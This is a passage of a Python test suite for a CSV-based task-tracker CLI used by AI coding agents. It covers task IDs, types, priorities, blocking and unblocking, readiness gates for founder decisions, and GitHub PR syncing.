        self.assertEqual(self.tracker("add", "--type", "chore", "x").stdout.splitlines()[0], "added T-010: x")
        self.put([row("T-099")])
        self.assertEqual(self.tracker("add", "--type", "chore", "y").stdout.splitlines()[0], "added T-100: y")
        self.put([row("T-8"), row("T-12")])
        self.assertEqual(self.tracker("add", "--type", "chore", "z").stdout.splitlines()[0], "added T-13: z")
        self.put([])
        self.assertEqual(self.tracker("add", "--type", "chore", "first").stdout.splitlines()[0], "added T-1: first")

    def test_32_row_filter_value_is_set_so_next_sees_the_row(self):
        self.conf_extra = "ROW_FILTER=owner=eng\n"
        self.write_conf()
        self.put([row("T-300", "Not ours", Owner="Design"), row("T-200", "Ours")])
        r = self.tracker("add", "--type", "chore", "Idea")
        self.assertEqual(r.stdout.splitlines()[0], "added T-301: Idea", r.stderr)  # ids are shared with the rows the filter hides
        self.assertEqual(self.rows()["T-301"]["Owner"], "eng")
        self.assertIn("NEW T-301 | Idea", self.tracker("next").stdout.splitlines())

    def test_33_notes_need_a_column_and_the_conf_can_name_it(self):
        self.put([row("T-101")])
        before = self.csv_bytes()
        r = self.tracker("add", "--type", "chore", "Idea", "--notes", "details")
        self.assertEqual(r.returncode, 2)
        self.assertIn("no notes column", r.stderr)
        self.assertEqual(self.csv_bytes(), before)
        self.assertEqual(self.tracker("add", "--type", "chore", "Idea").returncode, 0)  # no notes: no column needed
        self.conf_extra = "NOTES_COL='Open Qs'\n"
        self.write_conf()
        self.assertEqual(self.tracker("add", "--type", "chore", "Second", "--notes", "details").returncode, 0)
        self.assertEqual(self.rows()["T-103"]["Open Qs"], "details")

    def test_34_crlf_file_without_final_newline_is_kept(self):
        text = render([row("T-101", "Keep, this")], header=HEADER + ["Type", "Priority"], eol="\r\n").rstrip("\r\n")
        writef(os.path.join(self.fake, "tracker.csv"), text, "w")
        self.assertEqual(self.tracker("add", "--type", "chore", "Idea").returncode, 0)
        out = self.csv_bytes().decode()
        self.assertTrue(out.startswith(text + "\r\n"))
        self.assertTrue(out.endswith("\r\n"))
        self.assertEqual(self.rows()["T-102"]["Title"], "Idea")

    def test_35_dry_run_writes_nothing(self):
        self.put([row("T-101")], header=self.NOTES)
        before = self.csv_bytes()
        r = self.tracker("add", "--type", "chore", "Idea", "--notes", "why", "--dry-run")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.splitlines()[0], "dry run: would add T-102: Idea")
        self.assertIn("Notes=why", r.stdout)
        self.assertIn("Status=Not started", r.stdout)
        self.assertEqual(self.csv_bytes(), before)
        self.assertNotIn("PUT", self.log("gh.log"))

    def test_36_empty_title_is_refused(self):
        self.put([row("T-101")])
        r = self.tracker("add", "--type", "chore", "   ")
        self.assertEqual(r.returncode, 2)
        self.assertNotIn("PUT", self.log("gh.log"))

    def test_37_409_retry_picks_the_next_free_id_again(self):
        self.put([row("T-101")])
        race = os.path.join(self.d, "race.csv")
        writef(race, render([row("T-101"), row("T-102", "Added by someone else")]))
        r = self.tracker("add", "--type", "chore", "Mine", env={"FAKE_GH_RACE": race})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("sha conflict, retry 1/5", r.stderr)
        self.assertEqual(r.stdout.splitlines()[0], "added T-103: Mine")
        self.assertEqual({k: v["Title"] for k, v in self.rows().items()}, {"T-101": "Thing", "T-102": "Added by someone else", "T-103": "Mine"})

class TaskType(Sandbox):
    """2026-11-30: no tracker had a type, so a builder learnt intent from the title alone; a bug could ship without a reproducing
    test and a feature without a real-path demo. Every row now carries a Type that work-the-tracker maps to a process."""

    def test_90_add_refuses_a_missing_or_unknown_type_and_adds_the_column(self):
        self.put([row("T-101")])
        before = readf(os.path.join(self.fake, "tracker.csv"))
        for extra in ([], ["--type", "epic"]):
            r = self.tracker("add", "Idea", *extra)
            self.assertEqual(r.returncode, 2, extra)
            self.assertIn("--type", r.stderr)
        self.assertEqual(readf(os.path.join(self.fake, "tracker.csv")), before)
        r = self.tracker("add", "Crash on save", "--type", "Bug")
        self.assertEqual(r.returncode, 0, r.stderr)
        got = self.rows()
        self.assertEqual((got["T-102"]["Type"], got["T-101"]["Type"]), ("bug", ""))
        self.assertTrue(readf(os.path.join(self.fake, "tracker.csv")).splitlines()[0].endswith(",Type,Priority"))

    def test_91_set_validates_type_and_adds_the_column_to_an_old_file(self):
        self.put([row("T-101")])
        r = self.tracker("set", "T-101", "--field", "Type", "--value", "epic")
        self.assertEqual(r.returncode, 2)
        self.assertIn("feature, bug, improvement, chore", r.stderr)
        self.assertNotIn("-X PUT", self.log("gh.log"))
        r = self.tracker("set", "T-101", "--field", "type", "--value", " Feature ")
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "set T-101 Type"), r.stderr)
        self.assertEqual(self.rows()["T-101"]["Type"], "feature")

    def test_92_next_prints_the_type_and_asks_to_classify_an_unset_row(self):
        self.put([row("T-101", "Old row"), row("T-102", "Typed", Milestone="M2")], header=HEADER + ["Type"])
        out = self.tracker("next").stdout.splitlines()
        self.assertEqual(out[:2], ["NEXT NEW T-101", "TYPE unset (classify it: tracker set T-101 --field Type --value feature|bug|improvement|chore)"])
        self.tracker("set", "T-101", "--field", "Type", "--value", "improvement")
        self.assertEqual(self.tracker("next").stdout.splitlines()[1], "TYPE improvement")
        self.assertEqual(json.loads(self.tracker("next", "--json").stdout)["next"], {"kind": "NEW", "task": "T-101", "type": "improvement"})
        self.assertIn("Type: improvement", self.tracker("show", "T-101").stdout.splitlines())

    def test_93_list_shows_and_filters_by_type(self):
        self.put([row("T-101", "A", Type="bug"), row("T-102", "B", Type="feature"), row("T-103", "C")], header=HEADER + ["Type"])
        self.assertEqual(self.tracker("list").stdout.splitlines(),
                         ["T-101 | P2 | Not started | bug | A", "T-102 | P2 | Not started | feature | B", "T-103 | P2 | Not started | unset | C", "3 rows"])
        self.assertEqual(self.tracker("list", "--type", "bug").stdout.splitlines(), ["T-101 | P2 | Not started | bug | A", "1 rows (type bug)"])
        self.assertEqual([x["type"] for x in json.loads(self.tracker("list", "--json").stdout)], ["bug", "feature", ""])


class PriorityAndAgent(Sandbox):
    """2026-12-04: Priority (P0..P3, blank = P2) orders `next`; Agent records who claimed and built each task and survives done."""

    def test_94_next_picks_by_priority_then_number(self):
        self.put([row("T-101", "Low", Priority="P3"), row("T-102", "Blank"), row("T-103", "Urgent", Priority="P0")], header=HEADER + ["Priority"])
        nxt = self.tracker("next").stdout.splitlines()
        self.assertEqual(nxt[0], "NEXT NEW T-103")
        self.assertEqual([l for l in nxt if l.startswith("NEW")], ["NEW T-103 | Urgent", "NEW T-102 | Blank", "NEW T-101 | Low"])

    def test_95_add_takes_priority_and_set_validates_it(self):
        self.put([row("T-101")])
        self.assertEqual(self.tracker("add", "Fire", "--type", "bug", "--priority", "p0").returncode, 0)
        self.assertEqual(self.rows()["T-102"]["Priority"], "P0")
        self.assertEqual(self.tracker("add", "Idea", "--type", "chore").returncode, 0)
        self.assertEqual(self.rows()["T-103"]["Priority"], "P2")
        r = self.tracker("set", "T-101", "--field", "Priority", "--value", "high")
        self.assertEqual(r.returncode, 2)
        self.assertIn("P0, P1, P2, P3", r.stderr)
        self.assertEqual(self.tracker("set", "T-101", "--field", "priority", "--value", " p1 ").returncode, 0)
        self.assertEqual(self.rows()["T-101"]["Priority"], "P1")

    def test_96_agent_name_from_env(self):
        import importlib.machinery, importlib.util
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "bin", "tracker")
        spec = importlib.util.spec_from_loader("tracker_mod", importlib.machinery.SourceFileLoader("tracker_mod", path))
        m = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(m)
        keep = dict(os.environ)
        try:
            for k in [k for k in os.environ if k.startswith(("CLAUDE", "CODEX_", "TRACKER_", "ANTHROPIC_MODEL", "CURSOR", "AGY_", "ANTIGRAVITY_"))]:
                del os.environ[k]
            os.environ["TRACKER_ENV"] = "vps"
            self.assertEqual(m.agent_name({}), "manual@vps")
            os.environ["AGY_SESSION_ID"] = "s1"
            self.assertEqual(m.agent_name({}), "agy@vps")
            self.assertEqual(m.actor_name({}), "agy/unknown@vps")
            del os.environ["AGY_SESSION_ID"]
            os.environ["ANTIGRAVITY_AGENT"] = "1"
            self.assertEqual(m.agent_name({}), "agy@vps")
            self.assertEqual(m.actor_name({}), "agy/unknown@vps")
            del os.environ["ANTIGRAVITY_AGENT"]
            self.assertEqual(m.harness_name(), "manual")
            os.environ.update(CLAUDECODE="1", ANTHROPIC_MODEL="opus")
            self.assertEqual(m.agent_name({}), "claude/opus@vps")
            os.environ["TRACKER_AGENT"] = "cursor"
            self.assertEqual(m.agent_name({}), "cursor@vps")
        finally:
            os.environ.clear()
            os.environ.update(keep)


class Unblock(Sandbox):
    """`tracker unblock`: his answer to a Blocked row (or a block that no longer holds) puts it back in the queue, whoever holds it.
    2026-11-07: six BH rows sat Blocked on "an earlier session left uncommitted work" after that work was saved, and only a hand edit
    of the CSV could clear them, so `next` found nothing to build."""
    NOTES = HEADER + ["Notes"]

    def blocked(self, task, **kw):
        return row(task, status="Blocked", Holder="old:run:abc", Environment="vps", Run="run9", Updated=ago(30),
                   Blocker="needs founder: resume that session, or take the work over?", **kw)

    def test_50_row_with_a_branch_becomes_a_leftover_and_keeps_the_answer(self):
        self.put([self.blocked("T-101", Branch="feat/t101-thing", PR="34", Notes="spec")], header=self.NOTES)
        r = self.tracker("unblock", "T-101", "--note", "take it  over", who="B")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.strip(), "unblocked T-101: leftover, `next` resumes feat/t101-thing first")
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Holder"], got["Environment"], got["Run"], got["Blocker"], got["Updated"]),
                         ("Building", "", "", "", "", ""))
        self.assertEqual((got["Branch"], got["PR"]), ("feat/t101-thing", "34"))
        self.assertRegex(got["Notes"], r"^spec\nAnswer \d{4}-\d\d-\d\d: take it over$")
        self.assertIn("LEFTOVER T-101", self.tracker("next").stdout)

    def test_51_row_without_a_branch_goes_back_to_not_started(self):
        self.put([self.blocked("T-102")])
        r = self.tracker("unblock", "T-102")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.strip(), "unblocked T-102: Not started, ready for the next build")
        got = self.rows()["T-102"]
        self.assertEqual((got["Status"], got["Holder"], got["Blocker"], got["Updated"]), ("Not started", "", "", ""))
        self.assertEqual(self.tracker("next").stdout.splitlines()[0], "NEXT NEW T-102")

    def test_52_refuses_a_row_that_is_not_blocked_or_a_note_with_nowhere_to_go(self):
        self.put([row("T-103"), self.blocked("T-104")])
        before = readf(os.path.join(self.fake, "tracker.csv"), "rb")
        r = self.tracker("unblock", "T-103")
        self.assertEqual(r.returncode, 2)
        self.assertIn("T-103 is Not started, not Blocked", r.stderr)
        r = self.tracker("unblock", "T-104", "--note", "answer")
        self.assertEqual(r.returncode, 2)
        self.assertIn("no notes column", r.stderr)
        self.assertEqual(readf(os.path.join(self.fake, "tracker.csv"), "rb"), before)
        self.assertNotIn("-X PUT", self.log("gh.log"))

def iso_now(minutes=0):
    return (dt.datetime.now(dt.timezone.utc) + dt.timedelta(minutes=minutes)).strftime("%Y-%m-%dT%H:%M:%SZ")


class TaskContext(Sandbox):
    """2026-11-15 audit: builders started cold. A Part-of PR on a claimed row lost its Left, vague ad-hoc rows were built from a title,
    and the claim printed one line, so each builder re-read the CSV (or guessed). Now: Part-of lands on active rows, a row needs
    criteria to be ready, and claim/show print the task card."""
    AC = HEADER + ["Acceptance criteria", "Tables"]

    def prs(self, *prs):
        writef(os.path.join(self.fake, "prs.json"), json.dumps(list(prs)))

    def test_60_part_of_on_a_claimed_row_keeps_its_pr_and_left(self):
        self.put([row("T-102", status="Claimed", Holder="laptop:runA:abc", Environment="laptop", Run="runA",
                      Branch="feat/t102-thing", Updated=ago(1))])
        self.prs({"number": 13, "headRefName": "feat/t102-thing", "mergedAt": iso_now(), "body": "Part of T-102\nLeft: wire up the webhook\n"})
        r = self.tracker("sync")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.strip(), "T-102 Claimed: #13 Part of merged, left: wire up the webhook")
        got = self.rows()["T-102"]
        self.assertEqual((got["Status"], got["Holder"], got["PR"], got["Next step"]), ("Claimed", "laptop:runA:abc", "#13", "wire up the webhook"))
        self.assertEqual(self.tracker("sync").stdout.strip(), "nothing to sync")  # idempotent: no write every sync
        self.assertEqual(self.log("gh.log").count("-X PUT"), 1)
        # a beat after the merge is newer than the PR's Left: the next sync must not put the old text back
        self.put([row("T-102", status="Building", Holder="laptop:runA:abc", Branch="feat/t102-thing", PR="#13",
                      **{"Next step": "newer plan", "Updated": iso_now(2)[:16] + "Z"})])
        self.assertEqual(self.tracker("sync").stdout.strip(), "nothing to sync")
        self.assertEqual(self.rows()["T-102"]["Next step"], "newer plan")

    def test_60b_part_of_from_a_side_branch_leaves_the_rows_own_pr(self):
        # 2026-11-22 T-411: side fix #182 (fix/matching-test-listing-expiry, "Part of T-411") merged while the task's own PR #181
        # on feat/t411-* was open. Sync set PR=#182 and Next step to #182's Left, so the card sent the next builder to a merged PR.
        self.put([row("T-102", status="In review", Holder="laptop:runA:abc", Branch="feat/t102-thing", PR="#12",
                      **{"Next step": "review the webhook", "Updated": ago(1)})])
        self.prs({"number": 13, "headRefName": "fix/unrelated-flaky-test", "mergedAt": iso_now(),
                  "body": "Part of T-102\nLeft: the T-102 work itself (PR 12)\n"})
        self.assertEqual(self.tracker("sync").stdout.strip(), "nothing to sync")
        got = self.rows()["T-102"]
        self.assertEqual((got["PR"], got["Next step"]), ("#12", "review the webhook"))
        # a row with no branch yet still takes the PR, as before
        self.put([row("T-102", status="Claimed", Holder="laptop:runA:abc", Updated=ago(1))])
        self.tracker("sync")
        self.assertEqual(self.rows()["T-102"]["PR"], "#13")

    def test_61_add_files_a_vague_task_as_blocked_with_the_reason(self):
        self.put([row("T-101", **{"Acceptance criteria": "returns 200"})], header=self.AC)
        r = self.tracker("add", "--type", "chore", "Idea")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.splitlines()[0], "added T-102: Idea (Blocked, not built until answered: no acceptance criteria)")
        got = self.rows()["T-102"]
        self.assertEqual(got["Status"], "Blocked")
        self.assertEqual(got["Blocker"], "needs founder: Before anyone builds \u201cIdea\u201d, what should done look like?")  # T-177: a phone card
        r = self.tracker("add", "--type", "chore", "Specd", "--notes", "GET /x returns 404 for an unknown id")
        self.assertEqual(r.stdout.splitlines()[0], "added T-103: Specd")
        self.assertEqual(self.rows()["T-103"]["Status"], "Not started")
        r = self.tracker("add", "--type", "chore", "Gated", "--notes", "Refund flow; needs the founder's ok on fees")
        self.assertIn("waits on a decision", r.stdout.splitlines()[0])
        self.assertEqual(self.rows()["T-104"]["Status"], "Blocked")
        # his answer makes it ready: unblock --note writes it into the criteria
        self.assertEqual(self.tracker("unblock", "T-104", "--note", "flat 2% fee").returncode, 0)
        self.assertEqual(self.rows()["T-104"]["Status"], "Not started")
        self.assertIn("NEW T-104 | Gated", self.tracker("next").stdout.splitlines())

    def test_62_next_and_claim_hold_a_vague_row_as_not_ready(self):
        self.put([row("T-101"), row("T-102", **{"Acceptance criteria": "needs the founder's ok\nAnswer 2026-11-01: yes, go"}),
                  row("T-103", **{"Acceptance criteria": "Spec first: which plans get it"})], header=self.AC)
        out = self.tracker("next").stdout.splitlines()
        self.assertEqual(out[0], "NEXT NEW T-102")
        self.assertIn("NOT READY T-101 | no acceptance criteria", out)
        self.assertIn("NOT READY T-103 | waits on a decision ('Spec first')", out)
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 2)
        self.assertIn("T-101 is not ready: no acceptance criteria", r.stderr)

    def test_62b_the_gate_ignores_quoted_text_and_done_when_and_catches_a_decisions_line(self):
        """T-51: a phrase inside backticks, double quotes or a Done when clause is not a request for a decision."""
        ready = ["Per the brief the label reads `needs the founder's approval`. Done when: page loads",
                 'The button says "needs the founder\'s approval". Done when: page loads',
                 "Problem: the page is slow. Done when: Telegram shows needs the founder's ok, then it is shipped\nTest loop: x",
                 "Problem: x.\nDecisions: none\nDone when: it works"]
        ready.append("Per the brief the label reads: needs the founder's approval. Done when: page loads")
        gated = ["Problem: x.\nDecisions: should the founder approve the refund fee",
                 "Pick the plan. The founder decides which one to ship.",
                 "Refund flow; needs the founder's ok on fees. Done when: it works"]
        self.put([row(f"T-{i}", **{"Acceptance criteria": t}) for i, t in enumerate(ready + gated, 1)], header=self.AC)
        out = self.tracker("next").stdout.splitlines()
        for i in range(1, len(ready) + 1):
            self.assertFalse(any(l.startswith(f"NOT READY T-{i} ") for l in out), (i, out))
        for i in range(len(ready) + 1, len(ready) + len(gated) + 1):
            self.assertTrue(any(l.startswith(f"NOT READY T-{i} | waits on a decision") for l in out), (i, out))

    def test_62b2_a_past_answer_is_ready_and_an_open_one_stays_gated(self):
        """T-362: GATE had no word boundary, so `founder answered` matched `founder answer`."""
        ready = ["Problem: x.\nRepair: the founder answered on 2026-12-25, he approved it\nDone when: it works"]
        gated = ["Problem: x.\nStill open: founder answer on the fee", "Problem: x.\nStill open: two founder decisions"]
        self.put([row(f"T-{i}", **{"Acceptance criteria": t}) for i, t in enumerate(ready + gated, 1)], header=self.AC)
        out = self.tracker("next").stdout.splitlines()
        self.assertFalse(any(l.startswith("NOT READY T-1 ") for l in out), out)
        for i in (2, 3):
            self.assertTrue(any(l.startswith(f"NOT READY T-{i} | waits on a decision") for l in out), (i, out))

    def test_62c_a_dated_record_line_is_not_a_request_but_the_same_words_in_the_problem_are(self):
        """T-119/T-339: T-74 waited on the words of its own answer, T-188 on its evidence, T-114 on "founder answer" inside his answer."""
        ready = ["Problem: x. Done when: it works\nAnswer 2026-12-25: founder on Telegram: go; the founder decides nothing else",
                 "Problem: x. Done when: it works\nEvidence 2026-12-20: the card said it needs the founder's ok",
                 "Problem: needs the founder's ok on fees.\nAnswer 2026-12-20: yes\nEvidence 2026-12-21: it had said needs the founder's ok"]
        gated = ["Problem: needs the founder's ok on fees.\nEvidence 2026-12-21: seen at f.txt:1",
                 "Answer 2026-12-20: yes, start\nProblem: needs the founder's ok on fees. Done when: it works"]
        self.put([row(f"T-{i}", **{"Acceptance criteria": t}) for i, t in enumerate(ready + gated, 1)], header=self.AC)
        out = self.tracker("next").stdout.splitlines()
        for i in range(1, 6):
            self.assertEqual(any(l.startswith(f"NOT READY T-{i} | waits on a decision") for l in out), i > 3, (i, out))

    def test_63_claim_prints_the_card_after_the_claimed_line_and_show_reprints_it(self):
        self.put([row("T-100", status="Done"), row("T-101", **{"Acceptance criteria": "returns 200\nwrites an audit row", "Tables": "users",
                                                                "Depends on": "T-100"})], header=self.AC)
        self.prs({"number": 9, "headRefName": "feat/t101-first", "mergedAt": "2026-10-30T10:00:00Z", "body": "Part of T-101\nLeft: the webhook\n"})
        self.assertEqual(self.tracker("sync").returncode, 0)
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        lines = r.stdout.splitlines()
        self.assertTrue(lines[0].startswith("CLAIMED T-101 branch feat/t101-thing claim 1111"), lines[0])
        card = lines[1:]
        self.assertEqual(card[0], "TASK CARD T-101 | Thing")
        for want in ("Acceptance criteria:", "  returns 200", "  writes an audit row", "Tables: users", "Depends on: T-100",
                     "Next step: the webhook", "Earlier PRs:", "  #9 Part of (merged 2026-10-30) from feat/t101-first: left: the webhook"):
            self.assertIn(want, card)
        self.assertFalse(any(re.search(r"\bbranch\s", l) for l in card), card)  # token-guard takes the first `branch <name>` of a prompt
        puts = self.log("gh.log").count("-X PUT")
        s = self.tracker("show", "T-101")
        self.assertEqual(s.returncode, 0, s.stderr)
        self.assertIn("TASK CARD T-101 | Thing", s.stdout)
        self.assertIn("Branch: feat/t101-thing", s.stdout)
        self.assertEqual(self.log("gh.log").count("-X PUT"), puts)  # read-only
        d = json.loads(self.tracker("show", "T-101", "--json").stdout)
        self.assertEqual(d["prs"][0]["left"], "the webhook")


class SetParkReopen(Sandbox):
    """2026-11-27 audit: with no command to change a field, park or cancel a task, agents rewrote the CSV with python and the auto-mode
    classifier refused it (13 denials in 5 phone sessions); 3 of 26 Blocked rows were parked or cancelled tasks kept as Blocked."""
    NOTES = HEADER + ["Notes"]

    def puts(self):
        return self.log("gh.log").count("-X PUT")

    def test_70_set_changes_one_cell_and_refuses_the_columns_other_commands_own(self):
        self.put([row("T-101", "keep, this", **{"Next step": "old"}), row("T-102", "é\nz", Updated="2026-11-01T10:00Z")])
        before = readf(os.path.join(self.fake, "tracker.csv"))
        r = self.tracker("set", "T-102", "--field", "next step", "--value", "wire the webhook, then test")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.strip(), "set T-102 Next step")
        got = self.rows()["T-102"]
        self.assertEqual((got["Next step"], got["Status"]), ("wire the webhook, then test", "Not started"))
        self.assertNotEqual(got["Updated"], "2026-11-01T10:00Z")
        self.assertRegex(got["Updated"], r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}Z$")
        after = readf(os.path.join(self.fake, "tracker.csv"))
        self.assertEqual(after.split("\nT-102")[0], before.split("\nT-102")[0])  # header and T-101 byte-identical
        n = self.puts()
        r = self.tracker("set", "T-102", "--field", "Next step", "--value", "wire the webhook, then test")
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "T-102 Next step unchanged"))
        self.assertEqual(self.puts(), n)
        for field, want in (("Nope", "no 'Nope' column"), ("Status", "tracker park"), ("Holder", "claim and release"),
                            ("Updated", "claim and release"), ("Task ID", "the task id")):
            r = self.tracker("set", "T-102", "--field", field, "--value", "x")
            self.assertEqual(r.returncode, 2, field)
            self.assertIn(want, r.stderr, field)
        self.assertEqual(self.tracker("set", "T-999", "--field", "PR", "--value", "#1").returncode, 2)
        self.assertEqual(self.puts(), n)

    def test_71_park_and_cancel_leave_the_blocked_list_and_stop_the_holder(self):
        self.put([row("T-101", status="Blocked", Blocker="needs founder: Parked by founder 10 Nov", Holder="old:run:abc", Updated=ago(30)),
                  row("T-102", "Alpha"), row("T-103", status="Done", PR="#4"), row("T-104")])
        r = self.tracker("claim", "T-102")
        self.assertEqual(r.returncode, 0, r.stderr)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t102-alpha")
        p = self.tracker("park", "T-101", "--note", "after the launch", who="B")
        self.assertEqual((p.returncode, p.stdout.strip()), (0, "parked T-101"), p.stderr)
        c = self.tracker("cancel", "T-102", "--note", "superseded by T-104", who="B")
        self.assertEqual((c.returncode, c.stdout.strip()), (0, "cancelled T-102"), c.stderr)
        rows = self.rows()
        self.assertEqual((rows["T-101"]["Status"], rows["T-101"]["Holder"]), ("Parked", ""))
        self.assertRegex(rows["T-101"]["Blocker"], r"^parked \d{4}-\d\d-\d\d: after the launch$")
        self.assertEqual((rows["T-102"]["Status"], rows["T-102"]["Holder"], rows["T-102"]["Branch"]), ("Cancelled", "", "feat/t102-alpha"))
        self.assertRegex(rows["T-102"]["Blocker"], r"^cancelled \d{4}-\d\d-\d\d: superseded by T-104$")
        out = self.tracker("next").stdout
        self.assertEqual(out.splitlines()[0], "NEXT NEW T-104", out)
        self.assertNotIn("T-101", out)
        self.assertNotIn("T-102", out)
        self.assertEqual(self.tracker("check", cwd=wt).returncode, 5)  # the builder of a cancelled task is told to stop
        self.assertIn("is Parked", self.tracker("claim", "T-101").stderr)
        r = self.tracker("park", "T-103", "--note", "x")
        self.assertEqual(r.returncode, 2)
        self.assertIn("T-103 is Done", r.stderr)
        self.assertEqual(self.tracker("park", "T-104").returncode, 2)  # a reason is required

    def test_72_reopen_puts_done_parked_or_cancelled_rows_back(self):
        self.put([row("T-101", status="Parked", Branch="feat/t101-thing", PR="#5", Blocker="parked 2026-11-10: later"),
                  row("T-102", status="Cancelled", Blocker="cancelled 2026-11-10: no"),
                  row("T-103", status="Done", Branch="feat/t103-thing", PR="#7", Notes="spec"), row("T-104"),
                  row("T-105", status="canceled")], header=self.NOTES)
        r = self.tracker("reopen", "T-101")
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "reopened T-101: leftover, `next` resumes feat/t101-thing first"), r.stderr)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Holder"], got["Blocker"], got["Branch"], got["PR"]), ("Building", "", "", "feat/t101-thing", "#5"))
        r = self.tracker("reopen", "T-102")
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "reopened T-102: Not started, ready for the next build"), r.stderr)
        self.assertEqual((self.rows()["T-102"]["Status"], self.rows()["T-102"]["Blocker"]), ("Not started", ""))
        r = self.tracker("reopen", "T-103", "--note", "the export  broke again")
        self.assertEqual(r.returncode, 0, r.stderr)
        got = self.rows()["T-103"]
        self.assertEqual((got["Status"], got["Branch"], got["PR"]), ("Not started", "", ""))  # a merged branch is not resumed
        self.assertRegex(got["Notes"], r"^spec\nReopened \d{4}-\d\d-\d\d: the export broke again$")
        self.assertEqual(self.tracker("reopen", "T-105").returncode, 0)  # the US spelling counts as Cancelled
        r = self.tracker("reopen", "T-104")
        self.assertEqual(r.returncode, 2)
        self.assertIn("T-104 is Not started, not Done, Parked or Cancelled", r.stderr)


class Asks(Sandbox):
    """A block carries a Default and the time it was Asked; a reversible one is taken 72 h later (2026-11-30: 6 of 18 founderos-jobs
    rows waited a median of 6.5 days on one person, with nothing said about what happens if no answer comes)."""
    ASK = HEADER + ["Asked", "Default", "Reversible"]
    NOTES = ASK + ["Notes"]

    def block(self, *extra, text="two ways to sort the list", needs="founder", task="T-101"):
        cls = ["--class", "access"] if needs == "founder" and "--class" not in extra else []
        return self.tracker("block", task, text, "--needs", needs, *cls, *extra)

    def asked(self, hours, task="T-101", **kw):
        return row(task, status="Blocked", **{"Blocker": "needs founder: sort by date or name?", "Asked": ago(hours), "Default": "sort by date",
                                              "Reversible": "yes", **kw})

    def test_80_block_is_refused_without_a_default_or_a_reason(self):
        self.put([row("T-101")])
        for extra, needle in (([], "--default"),
                              (["--default", "sort by date"], "--reversible"),
                              (["--default", "sort by date", "--reversible", "--why", "money"], "not both"),
                              (["--default", "wait for an answer", "--reversible"], "not waiting"),
                              (["--default", "leave it as it is", "--reversible"], "not waiting"),
                              (["--default", "ask again next week", "--reversible"], "not waiting")):
            r = self.block(*extra)
            self.assertEqual(r.returncode, 2, (extra, r.stdout, r.stderr))
            self.assertIn(needle, r.stderr)
        self.assertEqual(self.rows()["T-101"]["Status"], "Not started")  # a refusal writes and sends nothing
        self.assertEqual(self.log("notify.log"), "")
        self.assertEqual(self.block("--default", "x", "--reversible", needs="stakeholder").returncode, 2)

    def test_80b_founder_block_takes_only_the_five_classes(self):
        self.put([row("T-101"), row("T-102", "Other")])
        for extra in ([], ["--class", "test"], ["--class", "verify"]):
            r = self.tracker("block", "T-101", "two ways to sort", "--needs", "founder", "--default", "by date", "--reversible", *extra)
            self.assertEqual(r.returncode, 2, (extra, r.stderr))
            self.assertIn("take the default, write 'Decided <date> by Claude (reversible)", r.stderr)
        self.assertEqual(self.rows()["T-101"]["Status"], "Not started")
        self.assertEqual(self.log("notify.log"), "")
        for cls in ("money", "send", "irreversible", "access", "personal"):
            self.put([row("T-101")])
            r = self.tracker("block", "T-101", "need his call", "--needs", "founder", "--class", cls, "--default", "keep it", "--why", "access")
            self.assertEqual(r.returncode, 0, (cls, r.stderr))
            self.assertEqual(self.rows()["T-101"]["Status"], "Blocked", cls)
        self.put([row("T-101")])  # stakeholder needs no class
        self.assertEqual(self.tracker("block", "T-101", "need access", "--needs", "stakeholder", "--default", "ship without it").returncode, 0)

    def test_80c_deploy_and_verify_handbacks_are_refused_even_with_a_class(self):
        self.put([row("T-101")])
        for text in ("wait for the deploy, then it is live", "waiting for CI to finish", "please verify the change on prod", "run the live test on the real path"):
            r = self.block("--default", "keep it", "--why", "access", "--class", "access", text=text)
            self.assertEqual(r.returncode, 2, (text, r.stderr))
            self.assertEqual(self.rows()["T-101"]["Status"], "Not started")

    def test_80d_block_clears_the_holder_and_unblock_returns_not_started(self):
        self.put([row("T-101")])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-thing")
        r = self.tracker("block", "T-101", "need the DNS login", "--needs", "founder", "--class", "access", "--default", "keep it", "--why", "access", cwd=wt)
        self.assertEqual(r.returncode, 0, r.stderr)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Holder"], got["Environment"], got["Run"]), ("Blocked", "", "", ""))
        r = self.tracker("unblock", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.rows()["T-101"]["Status"], "Building" if got["Branch"] else "Not started")  # a branch is resumed as a leftover
        # routine-dispatch reads when it was answered: a leftover's Updated stays empty
        self.assertRegex(self.rows()["T-101"]["Answered"], r"^\d{4}-\d\d-\d\dT\d\d:\d\dZ$")

    def test_81_reversible_is_refused_for_money_secrets_data_and_sending(self):
        for text, default in (("which refund amount?", "full"), ("pick one", "delete the old rows"), ("rotate the API key?", "yes"),
                              ("which invoice layout?", "send the email to the client"), ("run it on prod data?", "yes"), ("pick one", "drop the table"),
                              ("which plan price?", "keep it"), ("may it run 5 real submissions?", "run them"),
                              ("which CV for this role?", "the second one"), ("his phone number?", "leave it out")):
            self.put([row("T-101")])
            r = self.block("--default", default, "--reversible", text=text)
            self.assertEqual(r.returncode, 2, (text, default, r.stdout))
            self.assertIn("--why", r.stderr)
        self.put([row("T-101")])
        self.assertEqual(self.block("--default", "keep it", "--why", "money", text="which plan price?").returncode, 0)
        self.assertEqual(self.rows()["T-101"]["Reversible"], "no")

    def test_82_block_records_the_ask_and_adds_the_columns(self):
        self.put([row("T-101"), row("T-102", "Other")])
